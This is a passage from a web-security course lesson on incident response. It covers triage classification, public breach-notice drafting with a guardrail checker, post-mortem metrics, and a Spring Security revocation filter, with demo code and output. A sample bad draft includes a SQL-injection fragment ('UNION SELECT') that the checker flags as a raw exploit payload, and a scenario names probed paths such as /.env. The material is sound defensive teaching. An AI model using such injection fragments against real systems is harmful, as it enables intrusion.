    windowUtc: '2026-11-30 02:10–02:15 UTC',
    exposedFields: ['email address', 'phone number'],
    unaffectedFields: ['password hashes', 'payment cards'],
  },
  {
    incidentId: 'INC-2026-1130-02',
    title: 'Automated bot scanned /.env and /wp-login.php (all 404/blocked)',
    dataExfiltrated: false,
    activeRootOrDbAccess: false,
    confirmedVulnExploited: false,
    secretLeaked: false,
    piiExposed: false,
    affectedUsers: 0,
    windowUtc: '2026-11-30 04:00–04:05 UTC',
    exposedFields: [],
    unaffectedFields: ['all data'],
  },
];

for (const sc of scenarios) {
  console.log(&#96;=== TRIAGE: &#36;{sc.incidentId} — &#36;{sc.title} ===&#96;);
  console.log(JSON.stringify(classifyIncident(sc), null, 2));
}

console.log('&#92;n=== PUBLIC DRAFT GUARDRAIL CHECK ===');
const badDraft =
  'We are 100% sure our DB at 10.0.1.24 is fine; it was the fault of intern using UNION SELECT.';
console.log('Bad draft check  -&gt;', JSON.stringify(validatePublicDraft(badDraft)));

const goodDraft = buildUserNotice(scenarios[0]);
console.log('Good draft check -&gt;', JSON.stringify(validatePublicDraft(goodDraft)));
console.log('&#92;n--- Approved User Advisory ---');
console.log(goodDraft);</code></pre>
<div class="out">=== TRIAGE: INC-2026-1130-01 — Compromised session exported 42 user records ===
{
  "severity": "SEV-1",
  "commanderRequired": true,
  "internalWarRoomMinutes": 15,
  "userNotificationRequired": true,
  "legalAndPrivacyReview": true,
  "regulatoryReference": "Check applicable personal-data breach deadlines (e.g., 72h benchmark under EU GDPR Art. 33 / local privacy law)"
}
=== TRIAGE: INC-2026-1130-02 — Automated bot scanned /.env and /wp-login.php (all 404/blocked) ===
{
  "severity": "SEV-3",
  "commanderRequired": false,
  "internalWarRoomMinutes": 0,
  "userNotificationRequired": false,
  "legalAndPrivacyReview": false,
  "regulatoryReference": "Log in daily security digest"
}

=== PUBLIC DRAFT GUARDRAIL CHECK ===
Bad draft check  -&gt; {"approved":false,"violations":["INTERNAL_HOST_OR_SECRET","UNVERIFIED_ABSOLUTE_CLAIM","INDIVIDUAL_BLAME","RAW_EXPLOIT_PAYLOAD"]}
Good draft check -&gt; {"approved":true,"violations":[]}

--- Approved User Advisory ---
Subject: Security Notice — Unauthorized access to email address, phone number
What happened: Between 2026-11-30 02:10–02:15 UTC, an unauthorized party used a compromised session to access an export endpoint.
Affected scope: 42 accounts (email address, phone number). NOT affected: password hashes, payment cards.
What we did: Blocked the source, revoked active sessions, rotated signing keys, and paused the endpoint pending patch verification.
What you should do: Sign in again, enable MFA if not active, and change your password elsewhere if reused.
Contact: security@labflow.demo (Reference: INC-2026-1130-01)</div>

<h3>6. Blameless post-mortem: turning an incident into permanent guardrails (Demo 4)</h3>
<p>Once the fire is out and users are safe, most student teams and hurried startups breathe a sigh of relief and move straight to the next feature ticket. That guarantees the exact same class of incident will strike again in three months. High-performing engineering teams always finish with a <strong>blameless post-mortem</strong> (post-incident review) within 48–72 hours while details are still fresh.</p>
<p><strong>What "blameless" really means (and what it does NOT mean):</strong> Blameless does <em>not</em> mean "nobody is accountable." It assumes every teammate acted with good intentions based on the tools and information available at the time. If you punish the developer who accidentally committed <code>.env</code> or forgot to check <code>sessionVersion</code> on one route, you teach the whole team one toxic lesson: <em>"next time you notice a security mistake, hide it!"</em> Instead, a blameless post-mortem asks: <strong>"Why did our engineering system allow a single human slip to cause a production breach?"</strong></p>
<p>Every solid post-mortem for a small team fits on 1–2 pages and contains four concrete parts:</p>
<ol>
<li><strong>Exact UTC timeline &amp; response metrics:</strong> Record <strong>Dwell Time / MTTD</strong> (Mean Time to Detect — attack start &rarr; alert), <strong>MTTC</strong> (Mean Time to Contain — alert &rarr; bleeding stopped), and <strong>MTTR</strong> (Mean Time to Recover — alert &rarr; clean service restored). Measuring these numbers tells you whether your real bottleneck is slow alerting, slow key rotation, or slow deploys.</li>
<li><strong>5 Whys root-cause chain:</strong> Keep asking "Why?" until you move past human error ("dev forgot") to a missing engineering control ("no shared middleware, no CI regression test verifying <code>401 SESSION_REVOKED</code>").</li>
<li><strong>What went well &amp; what got lucky:</strong> Celebrate working sensors ("our <code>401 &rarr; 200</code> alert fired in 4 minutes!") and honestly call out luck ("we only caught it quickly because one dev happened to be awake").</li>
<li><strong>Action items with a hard quality gate:</strong> Every action item MUST have an <strong>owner</strong>, a <strong>due date</strong>, and a <strong>concrete verification test</strong>. Reject vague wishes like <em>"remind developers to be more careful in code reviews"</em> — humans get tired; automated CI tests and pre-commit hooks do not.</li>
</ol>

<p>Demo 4 builds an automated post-mortem calculator and action-item quality gate that computes real response metrics from UTC events and rejects vague "be more careful" items:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-9-3-ung-pho/04-postmortem-timeline-builder.mjs</span>
<span class="tok-comment">// Offline blameless post-mortem calculator: computes Dwell/MTTD, MTTC, MTTR</span>
<span class="tok-comment">// and rejects vague or blaming action items that do not prevent recurrence.</span>

const incident = {
  id: 'INC-2026-1130-01',
  title: 'Stolen session remained valid after password change on export endpoint',
  events: [
    { ts: '2026-11-30T02:10:00Z', phase: 'ATTACK_START', note: 'First unauthorized request using stolen token sv=1' },
    { ts: '2026-11-30T02:14:00Z', phase: 'ALERT_FIRED', note: 'CRITICAL alert: anomalous export burst + IP change' },
    { ts: '2026-11-30T02:16:00Z', phase: 'TRIAGE_START', note: 'On-call engineer confirmed real incident and became IC' },
    { ts: '2026-11-30T02:18:00Z', phase: 'EVIDENCE_SAVED', note: 'Exported NDJSON logs + recorded SHA-256 checksum' },
    { ts: '2026-11-30T02:21:00Z', phase: 'CONTAINED', note: 'Blocked attacker IP, locked account, paused /api/invoices/export' },
    { ts: '2026-11-30T02:32:00Z', phase: 'KEYS_ROTATED', note: 'Rotated JWT signing key k1-&gt;k2 and dropped k1 immediately' },
    { ts: '2026-11-30T03:04:00Z', phase: 'RECOVERED', note: 'Deployed sessionVersion middleware fix + re-enabled export' },
  ],
  fiveWhys: [
    '1. Why did data leak? An attacker kept calling /api/invoices/export with a stolen token.',
    '2. Why did the stolen token still work after password reset? The export route did not check sessionVersion.',
    '3. Why did it skip sessionVersion? It parsed JWTs directly instead of using shared auth middleware.',
    '4. Why did that pass code review? No automated test checked that old tokens return 401 SESSION_REVOKED.',
    '5. Why was there no test? Our security checklist had no mandatory revocation regression test in CI.',
  ],
  proposedActions: [
    {
      id: 'ACT-01',
      title: 'Remind developers to be more careful in code reviews',
      owner: '',
      dueDate: '',
      verificationTest: '',
    },
    {
      id: 'ACT-02',
      title: 'Enforce shared sessionVersion middleware on all REST and refresh routes',
      owner: 'backend-lead',
      dueDate: '2026-12-03',
      verificationTest: 'npm test -- auth.revocation.test.mjs',
    },
    {
      id: 'ACT-03',
      title: 'Add CI regression test verifying 401 SESSION_REVOKED after password change',
      owner: 'qa-sec-dev',
      dueDate: '2026-12-04',
      verificationTest: 'GitHub Actions workflow security-regression passes on PR',
    },
    {
      id: 'ACT-04',
      title: 'Add feature kill-switch env flag and quarterly key-rotation drill on staging',
      owner: 'ops-oncall',
      dueDate: '2026-12-10',
      verificationTest: 'Staging drill completes rotation in under 15 minutes',
    },
  ],
};

function minutesBetween(isoA, isoB) {
  return Math.round((Date.parse(isoB) - Date.parse(isoA)) / 60_000);
}

const byPhase = Object.fromEntries(incident.events.map((e) =&gt; [e.phase, e.ts]));
const metrics = {
  dwellOrDetectMinutes: minutesBetween(byPhase.ATTACK_START, byPhase.ALERT_FIRED),
  timeToContainMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.CONTAINED),
  timeToRotateKeysMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.KEYS_ROTATED),
  timeToRecoverMinutes: minutesBetween(byPhase.ALERT_FIRED, byPhase.RECOVERED),
};

const VAGUE_ACTION_RE = /(be more careful|try harder|remind developers|pay attention)/i;

function auditActionItems(items) {
  return items.map((item) =&gt; {
    const reasons = [];
    if (VAGUE_ACTION_RE.test(item.title)) reasons.push('VAGUE_HUMAN_REMINDER');
    if (!item.owner) reasons.push('MISSING_OWNER');
    if (!item.dueDate) reasons.push('MISSING_DUE_DATE');
    if (!item.verificationTest) reasons.push('MISSING_VERIFICATION_TEST');
    return {
      id: item.id,
      status: reasons.length === 0 ? 'ACCEPTED' : 'REJECTED',
      reasons,
      title: item.title,
    };
  });
}

console.log(&#96;=== BLAMELESS POST-MORTEM: &#36;{incident.id} ===&#96;);
console.log('Title:', incident.title);
console.log('Metrics (minutes):', JSON.stringify(metrics));

console.log('&#92;n=== TIMELINE (UTC) ===');
for (const ev of incident.events) {
  console.log(&#96;  &#36;{ev.ts} | &#36;{ev.phase.padEnd(14)} | &#36;{ev.note}&#96;);
}

console.log('&#92;n=== 5 WHYS ROOT-CAUSE CHAIN ===');
for (const line of incident.fiveWhys) {
  console.log(' ', line);
}

console.log('&#92;n=== ACTION ITEM QUALITY GATE ===');
const audited = auditActionItems(incident.proposedActions);
for (const row of audited) {
  const detail = row.reasons.length ? &#96; (&#36;{row.reasons.join(', ')})&#96; : '';
  console.log(&#96;  &#36;{row.id} [&#36;{row.status}]&#36;{detail} -&gt; &#36;{row.title}&#96;);
}
const acceptedCount = audited.filter((r) =&gt; r.status === 'ACCEPTED').length;
const rejectedCount = audited.filter((r) =&gt; r.status === 'REJECTED').length;
console.log(&#96;SUMMARY: accepted=&#36;{acceptedCount} | rejected=&#36;{rejectedCount}&#96;);</code></pre>
<div class="out">=== BLAMELESS POST-MORTEM: INC-2026-1130-01 ===
Title: Stolen session remained valid after password change on export endpoint
Metrics (minutes): {"dwellOrDetectMinutes":4,"timeToContainMinutes":7,"timeToRotateKeysMinutes":18,"timeToRecoverMinutes":50}

=== TIMELINE (UTC) ===
  2026-11-30T02:10:00Z | ATTACK_START   | First unauthorized request using stolen token sv=1
  2026-11-30T02:14:00Z | ALERT_FIRED    | CRITICAL alert: anomalous export burst + IP change
  2026-11-30T02:16:00Z | TRIAGE_START   | On-call engineer confirmed real incident and became IC
  2026-11-30T02:18:00Z | EVIDENCE_SAVED | Exported NDJSON logs + recorded SHA-256 checksum
  2026-11-30T02:21:00Z | CONTAINED      | Blocked attacker IP, locked account, paused /api/invoices/export
  2026-11-30T02:32:00Z | KEYS_ROTATED   | Rotated JWT signing key k1-&gt;k2 and dropped k1 immediately
  2026-11-30T03:04:00Z | RECOVERED      | Deployed sessionVersion middleware fix + re-enabled export

=== 5 WHYS ROOT-CAUSE CHAIN ===
  1. Why did data leak? An attacker kept calling /api/invoices/export with a stolen token.
  2. Why did the stolen token still work after password reset? The export route did not check sessionVersion.
  3. Why did it skip sessionVersion? It parsed JWTs directly instead of using shared auth middleware.
  4. Why did that pass code review? No automated test checked that old tokens return 401 SESSION_REVOKED.
  5. Why was there no test? Our security checklist had no mandatory revocation regression test in CI.

=== ACTION ITEM QUALITY GATE ===
  ACT-01 [REJECTED] (VAGUE_HUMAN_REMINDER, MISSING_OWNER, MISSING_DUE_DATE, MISSING_VERIFICATION_TEST) -&gt; Remind developers to be more careful in code reviews
  ACT-02 [ACCEPTED] -&gt; Enforce shared sessionVersion middleware on all REST and refresh routes
  ACT-03 [ACCEPTED] -&gt; Add CI regression test verifying 401 SESSION_REVOKED after password change
  ACT-04 [ACCEPTED] -&gt; Add feature kill-switch env flag and quarterly key-rotation drill on staging
SUMMARY: accepted=3 | rejected=1</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — stopping at "we merged the patch" or promising "100% no impact" without checking logs.</strong> Merging a bug fix protects <em>future</em> requests, not past damage. Remember the real student upload incident (14/11/2026): fixing the upload route left previously uploaded files sitting in object storage with their old <code>Content-Type</code> until audited. Likewise, declaring "no data leaked" before inspecting logs and verifying that no rogue admin accounts, cron jobs, or SSH keys were planted turns a contained incident into a lingering compromise.</p></div>

<h3>7. What actually works vs. half-measures people think are enough</h3>
<table>
<thead>
<tr><th>Half-measure (looks safe, fails in real incidents)</th><th>What actually works</th></tr>
</thead>
<tbody>
<tr><td>Running <code>docker compose down -v</code> or rebooting the VPS immediately to "kick the hacker out".</td><td>Export logs + <code>docker diff</code> + SHA-256 checksum <em>first</em>, then apply surgical containment (lock account, block IP, pause affected route, or isolate container without deleting it).</td></tr>
<tr><td>Force-pushing Git history after leaking <code>.env</code> and assuming the secret is safe now.</td><td>Assume any secret pushed to a public repo is already scraped within seconds: <strong>rotate all exposed secrets first</strong>, revoke sessions, audit access logs, and only then scrub Git history + enable secret scanning (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Lesson 7.2</a>).</td></tr>
<tr><td>Updating <code>JWT_SECRET</code> or DB password in <code>.env</code> without restarting containers, dropping old DB sessions, or rotating derived/service keys.</td><td>Recreate running services with new runtime secrets, terminate old DB connections, drop the leaked <code>kid</code> immediately, and actively verify that an old token/key returns <code>401</code>/<code>403</code>.</td></tr>
<tr><td>Incrementing <code>sessionVersion</code> on password reset without verifying it on every REST endpoint and <code>/auth/refresh</code>.</td><td>Enforce a single shared authentication middleware checking <code>sessionVersion</code> + <code>accountLocked</code> on every protected route and refresh endpoint, guarded by a DB regression test.</td></tr>
<tr><td>Hiding a confirmed user-data breach or posting "100% safe" before finishing log inspection.</td><td>Notify affected users clearly once scope is verified (what leaked, what did not, what was fixed, what users should do), keep internal secrets/payloads out of public drafts, and check legal notification windows early.</td></tr>
<tr><td>Closing the post-mortem with "tell developers to be more careful next time".</td><td>Run a blameless 5 Whys review and attach an owner, due date, and automated CI test or pre-commit guardrail to every action item.</td></tr>
</tbody>
</table>

<h3>8. How does this look in Spring Boot / Java? &amp; advanced patterns</h3>
<p>If you work on a <a href="/courses/spring-boot">Spring Boot</a> backend during OJT or at an enterprise company, the exact same containment and emergency-revocation rules apply — just wired cleanly into Spring Security's filter chain. Instead of trusting a stateless JWT until its <code>exp</code> timestamp expires, you write a lightweight <code>OncePerRequestFilter</code> (or a custom <code>OAuth2TokenValidator&lt;Jwt&gt;</code>) that checks two things on every protected request: (1) a runtime <strong>feature kill-switch</strong> flag (<code>ContainmentFlagStore</code>, backed by Redis in multi-instance setups or a toggleable <code>AtomicBoolean</code> bean on a single VPS) for high-risk routes, and (2) the user's current <code>sessionVersion</code> and <code>locked</code> flag cached in Redis/DB.</p>
<p><strong>Three Spring Security pitfalls this snippet avoids:</strong> (1) <strong>Do NOT put <code>@Component</code> on <code>IncidentContainmentFilter</code></strong> — Spring Boot auto-registers any <code>Filter</code> bean as a top-level servlet filter <em>outside</em> <code>SecurityFilterChain</code>, where <code>SecurityContextHolder</code> is either not populated yet or already cleared (<code>auth == null</code>), turning your revocation check into a silent <strong>fail-open</strong> bypass. Instead, instantiate it inside <code>SecurityFilterChain</code> and wire it with <code>http.addFilterAfter(containmentFilter, BearerTokenAuthenticationFilter.class)</code>. (2) <strong>Fail closed:</strong> skip public routes in <code>shouldNotFilter</code>, and return <code>401</code> if any protected <code>/api/**</code> request reaches the filter without a verified <code>Jwt</code>. (3) <strong>Cast numeric claims via <code>Number</code>:</strong> JSON decoders may parse claim <code>sv</code> as either <code>Integer</code> or <code>Long</code>, so narrowing through <code>Number</code> prevents a <code>ClassCastException</code>.</p>
<p>Quick Java syntax note before reading the snippet: <code>OncePerRequestFilter</code> guarantees your security check runs once per HTTP request; <code>record</code> (Java 16+) defines a concise immutable data class (<code>UserSecurityState</code>); and <code>HttpServletResponse.SC_UNAUTHORIZED</code> / <code>SC_SERVICE_UNAVAILABLE</code> are standard constants for HTTP <code>401</code> and <code>503</code>. (This illustrative snippet is not executed in this lesson; it implements the same surgical containment and <code>sessionVersion</code> revocation behaviour as Demos 1 and 2 above.)</p>

<pre><code class="language-java"><span class="tok-comment">// IncidentContainmentFilter.java (illustrative Spring Boot 3 / Security 6 snippet, not executed in this lesson)</span>
import jakarta.servlet.FilterChain;
import jakarta.servlet.ServletException;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.core.Authentication;
import org.springframework.security.core.context.SecurityContextHolder;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.security.oauth2.server.resource.web.authentication.BearerTokenAuthenticationFilter;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.web.filter.OncePerRequestFilter;

import java.io.IOException;

<span class="tok-comment">// IMPORTANT: Do NOT annotate with @Component, or Spring Boot auto-registers it as a</span>
<span class="tok-comment">// servlet filter outside SecurityFilterChain where SecurityContextHolder is empty (fail-open).</span>
public class IncidentContainmentFilter extends OncePerRequestFilter {

    public record UserSecurityState(boolean locked, long sessionVersion) {}

    public interface SessionStateStore {
        UserSecurityState findByUserId(String userId);
    }

    <span class="tok-comment">// Backed by Redis in multi-instance deployments (or a shared AtomicBoolean bean on a single VPS)</span>
    public interface ContainmentFlagStore {
        boolean isInvoiceExportEnabled();
        void setInvoiceExportEnabled(boolean enabled);
    }

    private final SessionStateStore stateStore;
    private final ContainmentFlagStore flagStore;

    public IncidentContainmentFilter(SessionStateStore stateStore, ContainmentFlagStore flagStore) {
        this.stateStore = stateStore;
        this.flagStore = flagStore;
    }

    @Override
    protected boolean shouldNotFilter(HttpServletRequest request) {
        String uri = request.getRequestURI();
        return !uri.startsWith("/api/") || uri.startsWith("/api/auth/login") || uri.equals("/api/health");
    }

    @Override
    protected void doFilterInternal(
            HttpServletRequest request,
            HttpServletResponse response,
            FilterChain filterChain) throws ServletException, IOException {

        <span class="tok-comment">// Layer 2 surgical containment: pause only the affected export route</span>
        if ("/api/invoices/export".equals(request.getRequestURI()) &amp;&amp; !flagStore.isInvoiceExportEnabled()) {
            writeJsonError(response, HttpServletResponse.SC_SERVICE_UNAVAILABLE, "FEATURE_DISABLED_CONTAINMENT");
            return;
        }

        <span class="tok-comment">// Layer 1 emergency revocation (fail-closed): protected /api/** routes require a verified Jwt</span>
        Authentication auth = SecurityContextHolder.getContext().getAuthentication();
        if (auth == null || !(auth.getPrincipal() instanceof Jwt jwt)) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "UNAUTHORIZED");
            return;
        }

        <span class="tok-comment">// JSON claim "sv" may be parsed as Integer or Long — always narrow through Number</span>
        Object rawSv = jwt.getClaim("sv");
        if (!(rawSv instanceof Number svNumber)) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "SESSION_REVOKED");
            return;
        }

        long tokenSv = svNumber.longValue();
        UserSecurityState state = stateStore.findByUserId(jwt.getSubject());
        if (state == null || state.locked() || tokenSv != state.sessionVersion()) {
            writeJsonError(response, HttpServletResponse.SC_UNAUTHORIZED, "SESSION_REVOKED");
            return;
        }

        filterChain.doFilter(request, response);
    }

    private void writeJsonError(HttpServletResponse response, int status, String code) throws IOException {
        response.setStatus(status);
        response.setContentType("application/json");
        response.getWriter().write("{&#92;"error&#92;":&#92;"" + code + "&#92;"}");
    }
}

@Configuration
class SecurityConfig {
    @Bean
    SecurityFilterChain apiSecurity(
            HttpSecurity http,
            IncidentContainmentFilter.SessionStateStore stateStore,
            IncidentContainmentFilter.ContainmentFlagStore flagStore) throws Exception {
        IncidentContainmentFilter containmentFilter = new IncidentContainmentFilter(stateStore, flagStore);
        return http
                .oauth2ResourceServer(oauth2 -&gt; oauth2.jwt(jwt -&gt; {}))
                .authorizeHttpRequests(auth -&gt; auth
                        .requestMatchers("/api/auth/login", "/api/health").permitAll()
                        .requestMatchers("/api/**").authenticated())
                .addFilterAfter(containmentFilter, BearerTokenAuthenticationFilter.class)
                .build();
    }
}</code></pre>

<p>For <strong>dual-key rotation</strong> in Spring Security's OAuth2 Resource Server, asymmetric JWTs (RS256/ES256) published via a <strong>JWKS endpoint</strong> (<code>/.well-known/jwks.json</code>) make <code>kid</code> rotation automatic: publish the new public key alongside the old one during planned rotation, or remove the compromised <code>kid</code> and clear the JWKS cache immediately during an emergency.</p>

<p><strong>Four advanced incident-response patterns interviewers love to explore:</strong></p>
<ul>
<li><strong>Scenario Playbooks (5 must-have 1-page runbooks):</strong> Even a 2-person startup should keep five short markdown playbooks right inside its private ops repo: (1) <em>Leaked secret / <code>.env</code> in Git</em>, (2) <em>Suspected account or admin takeover</em>, (3) <em>Active SQLi/RCE on web container</em>, (4) <em>Malicious npm dependency</em> (<a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a>), and (5) <em>Ransomware or destructive database wipe</em> (covered next in <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4</a>).</li>
<li><strong>Tabletop Exercises &amp; Key-Rotation Drills (Game Days):</strong> A runbook you have never practiced is fiction at 2 AM. Spending 45 minutes once a quarter on staging to simulate <em>"<code>DATABASE_URL</code> and <code>JWT_SECRET</code> just leaked — rotate both and verify old tokens die"</em> uncovers missing permissions, forgotten services, and stale documentation before a real attacker finds them.</li>
<li><strong>Out-of-Band Communication:</strong> What if the incident itself is a compromised company Slack workspace or Google Workspace admin account? Teams prepare an independent backup channel (such as a separate Signal/phone tree or secondary admin account) so defenders are not discussing their containment plan right in front of the attacker.</li>
<li><strong>Chain of Custody &amp; Immutable Evidence Storage (WORM / Object Lock):</strong> Solving the Section 3 limitation where an attacker on a compromised VPS could overwrite both local logs and <code>SHA256SUMS.txt</code>, mature teams copy logs and disk/container snapshots directly to a write-once (<strong>WORM — Write Once Read Many / Object Lock</strong>) bucket alongside off-host SHA-256 hashes and a log of who accessed the evidence and when — critical for law enforcement, cyber insurance, or enterprise audits.</li>
</ul>

<h3>How companies do this in practice</h3>
<p>You do not need an enterprise budget to run disciplined incident response — small engineering teams borrow the lightest 20% of SRE and security practices that deliver 80% of the safety:</p>
<ul>
<li><strong>Two roles even on a 2–3 person team:</strong> During a <code>SEV-1</code>/<code>SEV-2</code> incident, one person acts as <strong>Incident Commander (IC)</strong> (owns the checklist, assigns tasks, posts status updates, stops two people from restarting the same database at once) and another acts as <strong>Operations Lead / Scribe</strong> (runs containment commands and pastes exact UTC timestamps and SHA-256 hashes into the incident doc).</li>
<li><strong>Secret Inventory kept alongside infrastructure docs:</strong> Every secret has a single row listing: <em>name, where it is generated, which containers/CI jobs read it, exact rotation command, and how to verify the old value stopped working</em>.</li>
<li><strong>Post-mortem review within 48–72 hours:</strong> The team spends 30 minutes walking through the timeline together, turns every systemic gap into tracked tickets (with CI tests), and updates the runbook so the next on-call engineer handles it in half the time. For deeper SRE on-call operations, see <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> and <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"Ten minutes ago, a teammate accidentally pushed <code>.env</code> containing <code>DATABASE_URL</code>, <code>JWT_SECRET</code>, and a Stripe secret key to a public GitHub repo. Walk me through your exact steps in order."</strong><br><em>Concise model answer:</em> Treat all exposed secrets as already compromised — automated bots scrape public commits within seconds, and <code>git push --force</code> does not erase copies already cloned. First, <strong>rotate every leaked secret immediately</strong> (database password + drop existing DB sessions, new <code>JWT_SECRET</code> dropping the old key immediately to invalidate tokens, rotate Stripe key) and verify the old credentials return <code>401</code>/<code>403</code>. Second, check DB, app, and Stripe logs for any unauthorized usage during the exposure window and preserve those logs. Third, scrub Git history and contact support if needed, enable GitHub Secret Scanning + pre-commit <code>gitleaks</code>, and write a blameless post-mortem so <code>.env</code> can never be committed again.</li>
<li><strong>"Your VPS Docker API container is showing signs of an active attack. Why shouldn't your very first command be <code>docker compose down</code> or rebooting the server?"</strong><br><em>Concise model answer:</em> Stopping or removing containers before capturing evidence destroys container logs not yet shipped off-host, in-memory state, and filesystem diffs (<code>docker diff</code>), leaving you unable to determine entry point or user impact. Furthermore, a restart does not revoke leaked secrets or patch the bug. The right sequence is: snapshot logs and SHA-256 checksums first, apply targeted containment (lock compromised accounts, block attacker IP, pause the vulnerable route or isolate the container from the public network), then rotate keys and patch from a clean build.</li>
<li><strong>"What is the difference between zero-downtime dual-key rotation (using <code>kid</code>) and emergency key revocation? When do you use each?"</strong><br><em>Concise model answer:</em> In planned zero-downtime rotation (routine hygiene, no suspected leak), you sign new tokens with <code>k2</code> while keeping <code>k1</code> in the verification key ring until existing tokens naturally expire, avoiding forced logouts. In emergency revocation (a signing key is leaked or suspected compromised), you immediately remove <code>k1</code> from the verification set — and bump <code>sessionVersion</code> or wipe refresh tokens — accepting a one-time logout for legitimate users to cut off attacker access immediately.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-9-3-ung-pho/01-containment-and-evidence.mjs</code> and observe all four phases: active exfiltration, SHA-256 integrity check catching a tampered IP, surgical containment stopping both the original IP and a second unrevoked device session, while <code>minh@labflow.demo</code> keeps getting <code>200 OK</code> on <code>/api/profile</code>. Next, add a second kill-switch flag <code>profileExportsEnabled</code> or simulate a third user <code>u-admin</code> whose session stays healthy, and verify your containment does not break unrelated accounts.</li>
<li>Run <code>node chay/sec-9-3-ung-pho/02-key-rotation-and-revocation.mjs</code>. Compare Stage 1 (<code>/api/broken/me</code> returning <code>200</code> vs. <code>/api/safe/me</code> returning <code>401 SESSION_REVOKED</code>), Stage 2 (dual-key <code>k1</code> + <code>k2</code> transition), and Stage 3 (emergency drop of <code>k1</code>). Then add a Stage 4 where you rotate <code>k2 &rarr; k3</code> cleanly without breaking <code>u-101</code>'s existing <code>k2</code> token.</li>
<li>Run <code>node chay/sec-9-3-ung-pho/03-incident-triage-and-comms.mjs</code>. Notice how <code>validatePublicDraft</code> catches all four mistakes in <code>badDraft</code>. Add a new scenario where <code>secretLeaked: true</code> and <code>dataExfiltrated: false</code> (like a leaked API key with 0 confirmed user records accessed) and confirm <code>classifyIncident</code> routes it to <code>SEV-2</code>.</li>
<li>Run <code>node chay/sec-9-3-ung-pho/04-postmortem-timeline-builder.mjs</code>. Inspect why <code>ACT-01</code> was rejected by <code>auditActionItems</code>. Replace <code>ACT-01</code> with a concrete engineering guardrail (e.g., adding pre-commit <code>gitleaks</code> with an owner, due date, and verification command) and re-run until <code>SUMMARY: accepted=4 | rejected=0</code>.</li>
</ol>
<p><strong>Done when:</strong> All four scripts exit cleanly with code 0 on your machine, Stage 4 in script 02 proves zero-downtime <code>k2 &rarr; k3</code> transition, your new scenario in script 03 classifies as <code>SEV-2</code>, and script 04 outputs <code>SUMMARY: accepted=4 | rejected=0</code>. Next up: what if an attacker wipes your database or encrypts your VPS with ransomware? Continue to <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4 — Backups and ransomware thinking</a>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Incident Commander (IC)</span><span class="v">The single person coordinating decisions, task assignments, and status updates during a live incident so teammates do not collide.</span></div>
<div class="kv"><span class="k">Containment</span><span class="v">Immediate actions taken to stop ongoing damage (locking an account, blocking an IP, pausing a route, isolating a container) with the smallest necessary blast radius.</span></div>
<div class="kv"><span class="k">Evidence Preservation &amp; SHA-256</span><span class="v">Exporting logs and system state before mutating/restarting servers, then storing the SHA-256 hash where an attacker cannot overwrite it (off-host, signed, incident channel, or WORM/Object Lock storage) so tampering is detected.</span></div>
<div class="kv"><span class="k">Zero-Downtime Key Rotation (<code>kid</code>)</span><span class="v">Transitioning signing keys by tagging tokens with a Key ID, verifying both old and new keys temporarily, then retiring the old key.</span></div>
<div class="kv"><span class="k">Emergency Revocation</span><span class="v">Immediately dropping a compromised key or incrementing <code>sessionVersion</code> so stolen tokens fail right away with <code>401</code>.</span></div>
<div class="kv"><span class="k">MTTD / MTTC / MTTR</span><span class="v">Core incident metrics: Mean Time to Detect, Mean Time to Contain, and Mean Time to Recover.</span></div>
<div class="kv"><span class="k">Blameless Post-Mortem</span><span class="v">A structured post-incident review focused on systemic root causes (5 Whys) and automated guardrails rather than punishing individuals.</span></div>
<div class="kv"><span class="k">Runbook / Playbook</span><span class="v">A short, pre-written, tested step-by-step checklist telling an on-call engineer exactly how to handle a specific incident type under pressure.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Follow the disciplined order under pressure: <strong>Preserve Evidence (SHA-256) &rarr; Surgical Containment &rarr; Rotate Keys &amp; Patch &rarr; Recover &amp; Notify &rarr; Blameless Post-Mortem</strong> — never start with a blind <code>docker compose down -v</code>.</li>
<li>Contain with the smallest effective blast radius: account lock + <code>sessionVersion</code> bump, IP block, and per-route kill-switch stop active exfiltration while keeping healthy features online.</li>
<li>Distinguish <strong>planned dual-key rotation</strong> (<code>kid</code> overlap, zero logouts) from <strong>emergency revocation</strong> (drop the leaked key and revoke sessions immediately), and always verify that old credentials actually fail.</li>
<li>Maintain a living <strong>Secret Inventory</strong> before an incident happens — knowing every key, where it is used, and how to rotate it without a rebuild cuts response time from days to minutes.</li>
<li>Communicate transparently once facts are verified: tell affected users what leaked, what did not, what you fixed, and what to do next — never hide breaches, leak internal secrets, or make unverified "100% safe" claims.</li>
<li>Every post-mortem must produce concrete system guardrails with an owner, due date, and automated verification test. Continue to <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">Lesson 9.4</a>, and explore related courses: <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a>, <a href="/courses/privacy-data-law">Privacy &amp; Data Protection Law</a>, <a href="/courses/blue-team-siem">Blue Team: Detection, SIEM &amp; Forensics</a>, <a href="/courses/docker">Docker</a>, and <a href="/courses/spring-boot">Spring Boot</a>.</li>
</ul>

<a class="link-card" href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
